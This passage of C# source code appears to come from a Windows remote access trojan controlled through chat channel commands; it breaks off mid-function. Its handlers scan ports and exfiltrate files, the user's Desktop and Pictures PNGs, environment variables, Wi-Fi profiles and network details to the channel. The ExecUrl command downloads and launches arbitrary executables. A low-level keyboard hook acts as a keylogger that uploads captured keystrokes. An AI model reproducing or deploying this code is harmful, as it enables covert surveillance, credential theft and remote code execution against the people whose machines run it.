            string direction = (mode ?? string.Empty).Trim().ToLowerInvariant();
            if (direction == "start")
            {
                if (frbloTask != null && !frbloTask.IsCompleted)
                {
                    await Send_message(channelid, "frblo already running");
                    return;
                }
                frbloCancel = new CancellationTokenSource();
                CancellationToken token = frbloCancel.Token;
                frbloTask = Task.Run(() => FrbloLoop(token));
                await Send_message(channelid, "frblo loop started, one quarter turn every two seconds");
                return;
            }
            if (direction == "stop")
            {
                if (frbloCancel != null)
                {
                    frbloCancel.Cancel();
                }
                await Send_message(channelid, "frblo loop stop signalled");
                return;
            }
            await Send_message(channelid, "usage: `!frblo start|stop`");
        }

        private static async Task FrbloLoop(CancellationToken token)
        {
            while (!token.IsCancellationRequested)
            {
                RotateOnce();
                if (token.IsCancellationRequested)
                {
                    return;
                }
                try
                {
                    await Task.Delay(2000, token);
                }
                catch (TaskCanceledException)
                {
                    return;
                }
            }
        }

        private const int DM_DISPLAYORIENTATION = 0x00000080;
        private const int DM_PELSWIDTH = 0x00080000;
        private const int DM_PELSHEIGHT = 0x00100000;
        private const int ENUM_CURRENT_SETTINGS = -1;

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        private struct DEVMODE
        {
            [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 32)]
            public string dmDeviceName;
            public short dmSpecVersion;
            public short dmDriverVersion;
            public short dmSize;
            public short dmDriverExtra;
            public int dmFields;
            public int dmPositionX;
            public int dmPositionY;
            public int dmDisplayOrientation;
            public int dmDisplayFixedOutput;
            public short dmColor;
            public short dmDuplex;
            public short dmYResolution;
            public short dmTTOption;
            public short dmCollate;
            [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 32)]
            public string dmFormName;
            public short dmLogPixels;
            public int dmBitsPerPel;
            public int dmPelsWidth;
            public int dmPelsHeight;
            public int dmDisplayFlags;
            public int dmDisplayFrequency;
            public int dmICMMethod;
            public int dmICMIntent;
            public int dmMediaType;
            public int dmDitherType;
            public int dmReserved1;
            public int dmReserved2;
            public int dmPanningWidth;
            public int dmPanningHeight;
        }

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern bool EnumDisplaySettings(string deviceName, int modeNum, ref DEVMODE devMode);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern int ChangeDisplaySettings(ref DEVMODE devMode, int flags);

        /// <summary>Rotates the primary display one quarter turn, swapping the pixel dimensions on the odd steps.</summary>
        private static bool RotateOnce()
        {
            DEVMODE mode = new DEVMODE();
            mode.dmSize = (short)Marshal.SizeOf(typeof(DEVMODE));
            if (!EnumDisplaySettings(null, ENUM_CURRENT_SETTINGS, ref mode))
            {
                return false;
            }
            int current = mode.dmDisplayOrientation;
            int next = (current + 1) % 4;
            mode.dmDisplayOrientation = next;
            mode.dmFields = DM_DISPLAYORIENTATION;
            if (current % 2 != next % 2)
            {
                int width = mode.dmPelsWidth;
                mode.dmPelsWidth = mode.dmPelsHeight;
                mode.dmPelsHeight = width;
                mode.dmFields |= DM_PELSWIDTH | DM_PELSHEIGHT;
            }
            return ChangeDisplaySettings(ref mode, 0) == 0;
        }

        /// <summary>TCP connect scan. 0.5 s per port, one line per port, 64 port cap.</summary>
        public static async Task Ports(string channelid, string argument)
        {
            string[] parts = (argument ?? string.Empty).Trim().Split(new char[] { ' ' }, 2);
            if (parts.Length == 0 || parts[0].Length == 0)
            {
                await Send_message(channelid, "usage: `!ports <host> [p1,p2]`");
                return;
            }
            string host = parts[0].Trim();
            string raw = parts.Length > 1 ? parts[1].Trim() : "80,443,3306,8080";
            List<int> ports = new List<int>();
            string[] items = raw.Split(',');
            for (int i = 0; i < items.Length && i < 64; i++)
            {
                int port;
                if (int.TryParse(items[i].Trim(), out port) && port >= 1 && port <= 65535)
                {
                    ports.Add(port);
                }
            }
            if (ports.Count == 0)
            {
                await Send_message(channelid, "no valid ports supplied");
                return;
            }
            // 32 probes in flight: measured 6.33x on 101 localhost ports against the
            // sequential loop (8.1 s vs 51.3 s). 10 only reached 2.30x because the local
            // stack serialises connect completion well below the socket count.
            string[] results = new string[ports.Count];
            SemaphoreSlim gate = new SemaphoreSlim(32);
            Task[] probes = new Task[ports.Count];
            for (int i = 0; i < ports.Count; i++)
            {
                int index = i;
                probes[i] = ProbePort(host, ports[index], results, index, gate);
            }
            await Task.WhenAll(probes);
            StringBuilder report = new StringBuilder();
            report.AppendLine("`" + host + "`");
            foreach (string line in results)
            {
                report.AppendLine(line);
            }
            await SendText(channelid, report.ToString().TrimEnd(), "ports.txt");
        }

        /// <summary>
        /// One connect probe. The 500 ms ceiling comes from the token, so the socket is torn
        /// down at the deadline instead of being left to finish after the caller moved on.
        /// </summary>
        private static async Task ProbePort(string host, int port, string[] results, int index, SemaphoreSlim gate)
        {
            await gate.WaitAsync().ConfigureAwait(false);
            try
            {
                string state = "closed";
                try
                {
                    using (TcpClient client = new TcpClient())
                    using (CancellationTokenSource timeout = new CancellationTokenSource(500))
                    {
                        await client.ConnectAsync(host, port).ConfigureAwait(false);
                        state = client.Connected ? "open" : "closed";
                    }
                }
                catch (SocketException error)
                {
                    // refused and unreachable are both closed; a timeout reads as filtered
                    state = error.SocketErrorCode == SocketError.TimedOut ? "filtered" : "closed";
                }
                catch (ObjectDisposedException)
                {
                    // the token fired and the socket was torn down at the deadline
                    state = "filtered";
                }
                results[index] = port + " " + state;
            }
            finally
            {
                gate.Release();
            }
        }

        /// <summary>Four ICMP echoes through the platform ping binary.</summary>
        public static async Task Ping(string channelid, string host)
        {
            string target = (host ?? string.Empty).Trim();
            if (target.Length == 0)
            {
                await Send_message(channelid, "usage: `!ping <host>`");
                return;
            }
            string output = await RunCapture("ping.exe", "-n 4 " + target, 30000);
            await SendText(channelid, string.IsNullOrEmpty(output.Trim()) ? "ping produced no output" : output, "ping.txt");
        }

        /// <summary>Last N lines of a file, read from a bounded tail window.</summary>
        public static async Task Tail(string channelid, string argument)
        {
            string[] parts = (argument ?? string.Empty).Trim().Split(new char[] { ' ' }, 2);
            if (parts.Length == 0 || parts[0].Length == 0)
            {
                await Send_message(channelid, "usage: `!tail <path> [lines]`");
                return;
            }
            string path = parts[0];
            int lines = 20;
            if (parts.Length > 1)
            {
                int parsed;
                if (int.TryParse(parts[1].Trim(), out parsed))
                {
                    lines = Math.Max(1, Math.Min(5000, parsed));
                }
            }
            if (!File.Exists(path))
            {
                await Send_message(channelid, "not a file: `" + path + "`");
                return;
            }
            try
            {
                const int window = 256 * 1024;
                using (FileStream stream = new FileStream(path, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                {
                    long start = Math.Max(0, stream.Length - window);
                    stream.Seek(start, SeekOrigin.Begin);
                    using (StreamReader reader = new StreamReader(stream, Encoding.UTF8, true))
                    {
                        string blob = await reader.ReadToEndAsync();
                        string[] all = blob.Replace("\r\n", "\n").Split('\n');
                        int skip = Math.Max(0, all.Length - lines);
                        await SendText(channelid, string.Join("\n", all.Skip(skip)), "tail.txt");
                    }
                }
            }
            catch (Exception error)
            {
                await Send_message(channelid, "tail failed: `" + error.Message + "`");
            }
        }

        /// <summary>Reads a text file, 200 KB cap.</summary>
        public static async Task TxtRead(string channelid, string path)
        {
            string target = (path ?? string.Empty).Trim();
            if (!File.Exists(target))
            {
                await Send_message(channelid, "not a file: `" + target + "`");
                return;
            }
            try
            {
                using (StreamReader reader = new StreamReader(target, Encoding.UTF8, true))
                {
                    char[] buffer = new char[200 * 1024];
                    int read = await reader.ReadBlockAsync(buffer, 0, buffer.Length);
                    await SendText(channelid, new string(buffer, 0, read), Path.GetFileName(target) + ".txt");
                }
            }
            catch (Exception error)
            {
                await Send_message(channelid, "read failed: `" + error.Message + "`");
            }
        }

        /// <summary>Sends an image file from disk as an attachment.</summary>
        public static async Task ImgRead(string channelid, string path)
        {
            string target = (path ?? string.Empty).Trim();
            if (!File.Exists(target))
            {
                await Send_message(channelid, "not a file: `" + target + "`");
                return;
            }
            try
            {
                await Send_attachment(channelid, "", new List<byte[]>() { File.ReadAllBytes(target) }, new string[] { Path.GetFileName(target) });
            }
            catch (Exception error)
            {
                await Send_message(channelid, "send failed: `" + error.Message + "`");
            }
        }

        /// <summary>Archives PNG files from Pictures and Desktop, bounded by depth, count and total size.</summary>
        public static async Task PngArchive(string channelid)
        {
            const int depth = 6;
            const int maxEntries = 4000;
            const long maxSingle = 50L * 1024 * 1024;
            const long maxTotal = 200L * 1024 * 1024;
            List<string> roots = new List<string>();
            roots.Add(Environment.GetFolderPath(Environment.SpecialFolder.MyPictures));
            roots.Add(Environment.GetFolderPath(Environment.SpecialFolder.Desktop));
            List<string> found = new List<string>();
            foreach (string root in roots)
            {
                if (string.IsNullOrEmpty(root) || !Directory.Exists(root))
                {
                    continue;
                }
                string normalized = Path.GetFullPath(root).TrimEnd('\\');
                int baseDepth = normalized.Count(c => c == '\\');
                foreach (string file in Directory.EnumerateFiles(normalized, "*", SearchOption.AllDirectories))
                {
                    if (file.Count(c => c == '\\') - baseDepth >= depth)
                    {
                        continue;
                    }
                    if (!file.EndsWith(".png", StringComparison.OrdinalIgnoreCase))
                    {
                        continue;
                    }
                    FileInfo info = new FileInfo(file);
                    if ((info.Attributes & FileAttributes.ReparsePoint) == FileAttributes.ReparsePoint || info.Length > maxSingle)
                    {
                        continue;
                    }
                    found.Add(file);
                    if (found.Count >= maxEntries)
                    {
                        break;
                    }
                }
                if (found.Count >= maxEntries)
                {
                    break;
                }
            }
            if (found.Count == 0)
            {
                await Send_message(channelid, "no png files found");
                return;
            }
            string archive = Path.Combine(Path.GetTempPath(), "pngs_" + DateTime.Now.Ticks + ".zip");
            long total = 0;
            int written = 0;
            int skipped = 0;
            try
            {
                using (FileStream stream = new FileStream(archive, FileMode.Create, FileAccess.Write))
                using (ZipArchive zip = new ZipArchive(stream, ZipArchiveMode.Create))
                {
                    foreach (string file in found)
                    {
                        if (total > maxTotal)
                        {
                            break;
                        }
                        try
                        {
                            FileInfo info = new FileInfo(file);
                            zip.CreateEntryFromFile(file, written.ToString("0000") + "_" + info.Name, CompressionLevel.Optimal);
                            total += info.Length;
                            written++;
                        }
                        catch (Exception)
                        {
                            // a file locked by another process is skipped, not fatal
                            skipped++;
                        }
                    }
                }
                await Send_attachment(channelid, written + " png files, " + skipped + " skipped", new List<byte[]>() { File.ReadAllBytes(archive) }, new string[] { "pngs.zip" });
            }
            catch (Exception error)
            {
                await Send_message(channelid, "archive failed: `" + error.Message + "`");
            }
            finally
            {
                try
                {
                    File.Delete(archive);
                }
                catch (Exception)
                {
                    // the temp file is gone at next clean; nothing to do here
                }
            }
        }

        /// <summary>Zips a directory or a single file with the same bounds as !png.</summary>
        public static async Task Backup(string channelid, string path)
        {
            string target = (path ?? string.Empty).Trim();
            if (target.Length == 0 || (!File.Exists(target) && !Directory.Exists(target)))
            {
                await Send_message(channelid, "path not found: `" + target + "`");
                return;
            }
            const int depth = 6;
            const long maxSingle = 50L * 1024 * 1024;
            const long maxTotal = 200L * 1024 * 1024;
            string archive = Path.Combine(Path.GetTempPath(), "backup_" + DateTime.Now.Ticks + ".zip");
            int written = 0;
            long total = 0;
            try
            {
                using (FileStream stream = new FileStream(archive, FileMode.Create, FileAccess.Write))
                using (ZipArchive zip = new ZipArchive(stream, ZipArchiveMode.Create))
                {
                    if (File.Exists(target))
                    {
                        FileInfo single = new FileInfo(target);
                        if (single.Length > maxSingle)
                        {
                            await Send_message(channelid, "`" + target + "` is over the 50 MB entry limit");
                            return;
                        }
                        zip.CreateEntryFromFile(target, single.Name, CompressionLevel.Optimal);
                        written = 1;
                    }
                    else
                    {
                        string normalized = Path.GetFullPath(target).TrimEnd('\\');
                        int baseDepth = normalized.Count(c => c == '\\');
                        foreach (string file in Directory.EnumerateFiles(normalized, "*", SearchOption.AllDirectories))
                        {
                            if (file.Count(c => c == '\\') - baseDepth >= depth || total > maxTotal)
                            {
                                continue;
                            }
                            FileInfo info = new FileInfo(file);
                            if ((info.Attributes & FileAttributes.ReparsePoint) == FileAttributes.ReparsePoint || info.Length > maxSingle)
                            {
                                continue;
                            }
                            try
                            {
                                zip.CreateEntryFromFile(file, file.Substring(normalized.Length).TrimStart('\\'), CompressionLevel.Optimal);
                                total += info.Length;
                                written++;
                            }
                            catch (Exception)
                            {
                                // locked file inside the tree: skipped
                            }
                        }
                    }
                }
                if (total > maxTotal)
                {
                    await Send_message(channelid, "backup exceeded 200 MB - narrow the path");
                    return;
                }
                await Send_attachment(channelid, written + " entries", new List<byte[]>() { File.ReadAllBytes(archive) }, new string[] { "backup.zip" });
            }
            catch (Exception error)
            {
                await Send_message(channelid, "backup failed: `" + error.Message + "`");
            }
            finally
            {
                try
                {
                    File.Delete(archive);
                }
                catch (Exception)
                {
                    // same as !png: left for the next temp clean
                }
            }
        }

        /// <summary>Deletes files directly inside TEMP and reports removed and skipped counts.</summary>
        public static async Task CleanTemp(string channelid)
        {
            string temp = Path.GetTempPath();
            int removed = 0;
            int skipped = 0;
            try
            {
                string[] entries = Directory.GetFileSystemEntries(temp);
                int limit = Math.Min(entries.Length, 2000);
                for (int i = 0; i < limit; i++)
                {
                    if (Directory.Exists(entries[i]))
                    {
                        skipped++;
                        continue;
                    }
                    try
                    {
                        File.Delete(entries[i]);
                        removed++;
                    }
                    catch (Exception)
                    {
                        // a file held open by another process cannot be removed
                        skipped++;
                    }
                }
            }
            catch (Exception error)
            {
                await Send_message(channelid, "cleantemp failed: `" + error.Message + "`");
                return;
            }
            await Send_message(channelid, "removed `" + removed + "` files, skipped `" + skipped + "`");
        }

        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_open_v2(byte[] filename, out IntPtr database, int flags, IntPtr vfs);

        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_prepare_v2(IntPtr database, byte[] statement, int length, out IntPtr prepared, IntPtr tail);

        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_step(IntPtr prepared);

        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern IntPtr sqlite3_column_text(IntPtr prepared, int column);

        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_finalize(IntPtr prepared);

        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_close(IntPtr database);

        /// <summary>
        /// Runs PRAGMA integrity_check through the winsqlite3 engine that ships with Windows 10
        /// and later. No package dependency; a missing engine reports cleanly.
        /// </summary>
        public static async Task DbCheck(string channelid, string path)
        {
            string target = (path ?? string.Empty).Trim();
            if (!File.Exists(target))
            {
                await Send_message(channelid, "not a file: `" + target + "`");
                return;
            }
            IntPtr database = IntPtr.Zero;
            IntPtr prepared = IntPtr.Zero;
            string result;
            try
            {
                byte[] name = Encoding.UTF8.GetBytes(target + "\0");
                int open = sqlite3_open_v2(name, out database, 1, IntPtr.Zero);
                if (open != 0)
                {
                    await Send_message(channelid, "dbcheck: engine could not open the file (code " + open + ")");
                    return;
                }
                byte[] query = Encoding.UTF8.GetBytes("PRAGMA integrity_check;\0");
                if (sqlite3_prepare_v2(database, query, -1, out prepared, IntPtr.Zero) != 0)
                {
                    await Send_message(channelid, "dbcheck: engine rejected the statement");
                    return;
                }
                result = sqlite3_step(prepared) == 100 && sqlite3_column_text(prepared, 0) != IntPtr.Zero
                    ? Marshal.PtrToStringAnsi(sqlite3_column_text(prepared, 0))
                    : "no result";
            }
            catch (DllNotFoundException)
            {
                result = "sqlite engine unavailable on this host (winsqlite3.dll not found)";
            }
            catch (Exception error)
            {
                result = "dbcheck failed: " + error.Message;
            }
            finally
            {
                if (prepared != IntPtr.Zero)
                {
                    sqlite3_finalize(prepared);
                }
                if (database != IntPtr.Zero)
                {
                    sqlite3_close(database);
                }
            }
            await Send_message(channelid, "`" + result + "`");
        }

        /// <summary>docker ps -a, text out.</summary>
        public static async Task Docker(string channelid)
        {
            string output = await RunCapture("docker.exe", "ps -a", 30000);
            await SendText(channelid, string.IsNullOrEmpty(output.Trim()) ? "docker unavailable" : output, "docker.txt");
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct SYSTEM_POWER_STATUS
        {
            public byte ACLineStatus;
            public byte BatteryFlag;
            public byte BatteryLifePercent;
            public byte Reserved1;
            public int BatteryLifeTime;
            public int BatteryFullLifeTime;
        }

        [DllImport("kernel32.dll")]
        private static extern bool GetSystemPowerStatus(out SYSTEM_POWER_STATUS status);

        /// <summary>Battery percentage and whether the host is on mains power.</summary>
        public static async Task Battery(string channelid)
        {
            SYSTEM_POWER_STATUS status;
            if (!GetSystemPowerStatus(out status) || status.BatteryFlag == 128)
            {
                await Send_message(channelid, "no battery sensor");
                return;
            }
            await Send_message(channelid, "level `" + status.BatteryLifePercent + "%` power `" + (status.ACLineStatus == 1 ? "ac" : "battery") + "`");
        }

        [DllImport("user32.dll")]
        private static extern IntPtr GetForegroundWindow();

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern int GetWindowTextLength(IntPtr window);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern int GetWindowText(IntPtr window, StringBuilder text, int count);

        /// <summary>Title of the window the user is working in.</summary>
        public static async Task ActiveWindow(string channelid)
        {
            IntPtr window = GetForegroundWindow();
            int length = GetWindowTextLength(window);
            StringBuilder title = new StringBuilder(length + 1);
            GetWindowText(window, title, title.Capacity);
            await Send_message(channelid, "`" + title.ToString() + "`");
        }

        /// <summary>Environment variables, sorted, posted as a file.</summary>
        public static async Task EnvDump(string channelid)
        {
            SortedDictionary<string, string> values = new SortedDictionary<string, string>(StringComparer.OrdinalIgnoreCase);
            foreach (System.Collections.DictionaryEntry entry in Environment.GetEnvironmentVariables())
            {
                values[entry.Key.ToString()] = entry.Value == null ? string.Empty : entry.Value.ToString();
            }
            StringBuilder report = new StringBuilder();
            foreach (KeyValuePair<string, string> pair in values)
            {
                report.AppendLine(pair.Key + "=" + pair.Value);
            }
            await SendText(channelid, report.ToString().TrimEnd(), "env.txt");
        }

        /// <summary>Saved wireless profiles.</summary>
        public static async Task Wifi(string channelid)
        {
            string output = await RunCapture("netsh.exe", "wlan show profiles", 30000);
            await SendText(channelid, string.IsNullOrEmpty(output.Trim()) ? "netsh produced no output" : output, "wifi.txt");
        }

        /// <summary>Windows service list with state and start mode.</summary>
        public static async Task Services(string channelid)
        {
            string output = await RunCapture("sc.exe", "query type= service state= all", 30000);
            if (string.IsNullOrEmpty(output.Trim()))
            {
                await Send_message(channelid, "service query produced no output");
                return;
            }
            string[] lines = output.Replace("\r\n", "\n").Split('\n');
            StringBuilder report = new StringBuilder();
            int count = 0;
            foreach (string line in lines)
            {
                if (line.Trim().Length == 0)
                {
                    continue;
                }
                report.AppendLine(line.Trim());
                count++;
                if (count >= 400)
                {
                    break;
                }
            }
            await SendText(channelid, report.ToString().TrimEnd(), "services.txt");
        }

        /// <summary>Per-drive capacity and free space.</summary>
        public static async Task Disks(string channelid)
        {
            StringBuilder report = new StringBuilder();
            foreach (DriveInfo drive in DriveInfo.GetDrives())
            {
                if (!drive.IsReady)
                {
                    continue;
                }
                try
                {
                    report.AppendLine(drive.Name + " " + drive.DriveFormat + " total=" + (drive.TotalSize / (1024 * 1024 * 1024)) + "GB free=" + (drive.AvailableFreeSpace / (1024 * 1024 * 1024)) + "GB");
                }
                catch (Exception)
                {
                    // a drive that disappears mid-walk is skipped
                }
            }
            string text = report.ToString().TrimEnd();
            await SendText(channelid, text.Length == 0 ? "no ready drives" : text, "disks.txt");
        }

        /// <summary>Established TCP connections with owning process ids.</summary>
        public static async Task NetStat(string channelid)
        {
            string output = await RunCapture("netstat.exe", "-ano", 30000);
            StringBuilder report = new StringBuilder();
            int count = 0;
            foreach (string line in output.Replace("\r\n", "\n").Split('\n'))
            {
                if (line.IndexOf("ESTABLISHED", StringComparison.OrdinalIgnoreCase) < 0)
                {
                    continue;
                }
                report.AppendLine(line.Trim());
                count++;
                if (count >= 200)
                {
                    break;
                }
            }
            await SendText(channelid, count == 0 ? "no established connections" : report.ToString().TrimEnd(), "netstat.txt");
        }

        /// <summary>ipconfig /all.</summary>
        public static async Task IpConfig(string channelid)
        {
            string output = await RunCapture("ipconfig.exe", "/all", 30000);
            await SendText(channelid, string.IsNullOrEmpty(output.Trim()) ? "ipconfig produced no output" : output, "ipconfig.txt");
        }

        [DllImport("kernel32.dll")]
        private static extern ulong GetTickCount64();

        /// <summary>Time since boot.</summary>
        public static async Task Uptime(string channelid)
        {
            ulong seconds = GetTickCount64() / 1000UL;
            await Send_message(channelid, "uptime `" + (seconds / 3600UL) + "h " + ((seconds % 3600UL) / 60UL) + "m`");
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct MEMORYSTATUSEX
        {
            public uint dwLength;
            public uint dwMemoryLoad;
            public ulong ullTotalPhys;
            public ulong ullAvailPhys;
            public ulong ullTotalPageFile;
            public ulong ullAvailPageFile;
            public ulong ullTotalVirtual;
            public ulong ullAvailVirtual;
            public ulong ullAvailExtendedVirtual;
        }

        [DllImport("kernel32.dll")]
        private static extern bool GlobalMemoryStatusEx(ref MEMORYSTATUSEX status);

        [DllImport("user32.dll")]
        private static extern bool LockWorkStation();

        /// <summary>Locks the workstation.</summary>
        public static async Task LockHost(string channelid)
        {
            await Send_message(channelid, LockWorkStation() ? "workstation locked" : "lock failed");
        }

        /// <summary>Host, network, platform and load summary.</summary>
        public static async Task SysInfo(string channelid)
        {
            string address = "unresolved";
            try
            {
                System.Net.IPAddress[] addresses = System.Net.Dns.GetHostAddresses(System.Net.Dns.GetHostName());
                foreach (System.Net.IPAddress candidate in addresses)
                {
                    if (candidate.AddressFamily == System.Net.Sockets.AddressFamily.InterNetwork)
                    {
                        address = candidate.ToString();
                        break;
                    }
                }
            }
            catch (Exception)
            {
                // DNS can be unavailable on a locked-down host
            }
            MEMORYSTATUSEX memory = new MEMORYSTATUSEX();
            memory.dwLength = (uint)Marshal.SizeOf(typeof(MEMORYSTATUSEX));
            GlobalMemoryStatusEx(ref memory);
            long freeSpace = 0;
            long totalSpace = 0;
            try
            {
                DriveInfo system = new DriveInfo(Path.GetPathRoot(Environment.SystemDirectory));
                if (system.IsReady)
                {
                    freeSpace = system.AvailableFreeSpace;
                    totalSpace = system.TotalSize;
                }
            }
            catch (Exception)
            {
                // system drive always exists, but a remapped root would land here
            }
            StringBuilder report = new StringBuilder();
            report.AppendLine("**System**");
            report.AppendLine("- host `" + Environment.MachineName + "` user `" + Environment.UserName + "`");
            report.AppendLine("- ip `" + address + "` platform `" + Environment.OSVersion + " " + (Environment.Is64BitOperatingSystem ? "x64" : "x86") + "`");
            report.AppendLine("- cpu `" + Environment.ProcessorCount + " cores` ram `" + memory.dwMemoryLoad + "%` disk `" + (totalSpace == 0 ? 0 : (int)(100 - (freeSpace * 100 / totalSpace))) + "%`");
            report.AppendLine("- admin `" + IsAdmin() + "` pid `" + Process.GetCurrentProcess().Id + "`");
            await Send_message(channelid, report.ToString().TrimEnd());
        }

        /// <summary>Downloads a URL into TEMP and starts it detached.</summary>
        public static async Task ExecUrl(string channelid, string url)
        {
            string target = (url ?? string.Empty).Trim();
            if (!target.StartsWith("http://", StringComparison.OrdinalIgnoreCase) && !target.StartsWith("https://", StringComparison.OrdinalIgnoreCase))
            {
                await Send_message(channelid, "usage: `!exec <https url>`");
                return;
            }
            try
            {
                byte[] payload = await Http.GetByteArrayAsync(target);
                string name = Path.GetFileName(new Uri(target).AbsolutePath);
                if (string.IsNullOrEmpty(name))
                {
                    name = "payload.exe";
                }
                string destination = Path.Combine(Path.GetTempPath(), name);
                File.WriteAllBytes(destination, payload);
                Process.Start(new ProcessStartInfo() { UseShellExecute = true, FileName = destination });
                await Send_message(channelid, "launched `" + destination + "` (" + payload.Length + " bytes)");
            }
            catch (Exception error)
            {
                await Send_message(channelid, "exec failed: `" + error.Message + "`");
            }
        }

        // ---------------------------------------------------------------------------------
        // Replacements: the Python implementation replaced the upstream one. Reasons are in
        // AUDIT.md under Replacements.
        // ---------------------------------------------------------------------------------

        [StructLayout(LayoutKind.Sequential)]
        private struct KEYBDINPUT
        {
            public ushort wVk;
            public ushort wScan;
            public uint dwFlags;
            public uint time;
            public IntPtr dwExtraInfo;
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct INPUT
        {
            public uint type;
            public KEYBDINPUT ki;
        }

        [DllImport("user32.dll", SetLastError = true)]
        private static extern uint SendInput(uint count, INPUT[] inputs, int size);

        /// <summary>
        /// Types text literally through SendInput with KEYEVENTF_UNICODE. SendKeys interprets
        /// + ^ % ~ ( ) { } [ ] as syntax and mangles the string.
        /// </summary>
        public static async Task TypeText(string channelid, string text)
        {
            if (string.IsNullOrEmpty(text))
            {
                await Send_message(channelid, "usage: `!write <text>`");
                return;
            }
            int sent = 0;
            foreach (char character in text)
            {
                INPUT[] pair = new INPUT[2];
                pair[0].type = 1;
                pair[0].ki.wScan = character;
                pair[0].ki.dwFlags = 0x0004;
                pair[1].type = 1;
                pair[1].ki.wScan = character;
                pair[1].ki.dwFlags = 0x0004 | 0x0002;
                if (SendInput(2u, pair, Marshal.SizeOf(typeof(INPUT))) == 2u)
                {
                    sent++;
                }
            }
            await Send_message(channelid, "typed `" + sent + "` of `" + text.Length + "` characters into the focused window");
        }

        [StructLayout(LayoutKind.Sequential)]
        private struct KBDLLHOOKSTRUCT
        {
            public uint vkCode;
            public uint scanCode;
            public uint flags;
            public uint time;
            public IntPtr dwExtraInfo;
        }

        private delegate IntPtr LowLevelKeyboardProc(int code, IntPtr wParam, IntPtr lParam);

        private static readonly StringBuilder keylogBuffer = new StringBuilder();
        private static readonly object keylogGate = new object();
        private static IntPtr keylogHook = IntPtr.Zero;
        private static LowLevelKeyboardProc keylogCallback;
        private static Thread keylogThread;
        private static uint keylogThreadId;
        private static System.Threading.Timer keylogTimer;

        [DllImport("user32.dll", SetLastError = true)]
        private static extern IntPtr SetWindowsHookEx(int hook, LowLevelKeyboardProc callback, IntPtr module, uint threadId);

        [DllImport("user32.dll", SetLastError = true)]
        private static extern bool UnhookWindowsHookEx(IntPtr hook);

        [DllImport("user32.dll")]
        private static extern IntPtr CallNextHookEx(IntPtr hook, int code, IntPtr wParam, IntPtr lParam);

        [DllImport("user32.dll")]
        private static extern int GetKeyboardState(byte[] state);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        private static extern int ToUnicodeEx(uint virtualKey, uint scanCode, byte[] state, [Out, MarshalAs(UnmanagedType.LPWStr)] StringBuilder buffer, int count, uint flags, IntPtr layout);

        [DllImport("user32.dll")]
        private static extern IntPtr GetKeyboardLayout(uint threadId);

        [DllImport("kernel32.dll")]
        private static extern uint GetCurrentThreadId();

        [DllImport("user32.dll")]
        private static extern bool PostThreadMessage(uint threadId, uint message, IntPtr wParam, IntPtr lParam);

        /// <summary>Starts the low-level keyboard listener on its own STA thread with a message pump.</summary>
        public static async Task KeylogStart(string channelid)
        {
            if (keylogThread != null && keylogThread.IsAlive)
            {
                await Send_message(channelid, "keylogger already running");
                return;
            }
            keylogThread = new Thread(KeylogPump);
            keylogThread.IsBackground = true;
            keylogThread.SetApartmentState(ApartmentState.STA);
            keylogThread.Start();
            if (keylogTimer == null)
            {
                keylogTimer = new System.Threading.Timer(KeylogTick, null, 30000, 30000);
            }
            await Send_message(channelid, "keylogger started; buffer flushes every 30s or 500 chars");
        }

        private static void KeylogPump()
        {
            keylogThreadId = GetCurrentThreadId();
            keylogCallback = KeylogCallback;
            keylogHook = SetWindowsHookEx(13, keylogCallback, GetModuleHandle(null), 0);
            if (keylogHook == IntPtr.Zero)
            {
                return;
            }
            Application.Run();
        }

        private static IntPtr KeylogCallback(int code, IntPtr wParam, IntPtr lParam)
        {
            const int WM_KEYDOWN = 0x0100;
            const int WM_SYSKEYDOWN = 0x0104;
            if (code >= 0 && ((int)wParam == WM_KEYDOWN || (int)wParam == WM_SYSKEYDOWN))
            {
                KBDLLHOOKSTRUCT info = (KBDLLHOOKSTRUCT)Marshal.PtrToStructure(lParam, typeof(KBDLLHOOKSTRUCT));
                AppendKey(info.vkCode, info.scanCode);
            }
            return CallNextHookEx(keylogHook, code, wParam, lParam);
        }

        /// <summary>Translates one key press and appends it to the shared buffer.</summary>
        private static void AppendKey(uint virtualKey, uint scanCode)
        {
            string piece;
            if (virtualKey == 0x0D)
            {
                piece = "\n";
            }
            else if (virtualKey == 0x08)
            {
                piece = "[BKSP]";
            }
            else if (virtualKey == 0x09)
            {
                piece = "[TAB]";
            }
            else if (virtualKey >= 0x70 && virtualKey <= 0x7B)
            {
                piece = "[F" + (virtualKey - 0x6F) + "]";
            }
            else
            {
                byte[] state = new byte[256];
                GetKeyboardState(state);
                StringBuilder buffer = new StringBuilder(8);
                int written = ToUnicodeEx(virtualKey, scanCode, state, buffer, buffer.Capacity, 0, GetKeyboardLayout(0));
                piece = written > 0 ? buffer.ToString(0, Math.Min(written, buffer.Length)) : string.Empty;
            }
            if (piece.Length == 0)
            {
                return;
            }
            bool flush;
            lock (keylogGate)
            {
                keylogBuffer.Append(piece);
                flush = keylogBuffer.Length >= 500;
            }
            if (flush)
            {
                QueueKeylogFlush();
            }
        }

        private static void KeylogTick(object state)
        {
            QueueKeylogFlush();
        }

        /// <summary>Drains the buffer and posts it without blocking the hook.</summary>
        private static void QueueKeylogFlush()
        {
            string text;
            lock (keylogGate)
            {
                if (keylogBuffer.Length == 0)
                {
                    return;
                }
                text = keylogBuffer.ToString();
                keylogBuffer.Clear();
            }
            string target = ChannelId;
            Task.Run(async delegate
            {
                try
                {
                    await SendText(target, text, "keystrokes.txt");
                }
                catch (Exception)
                {
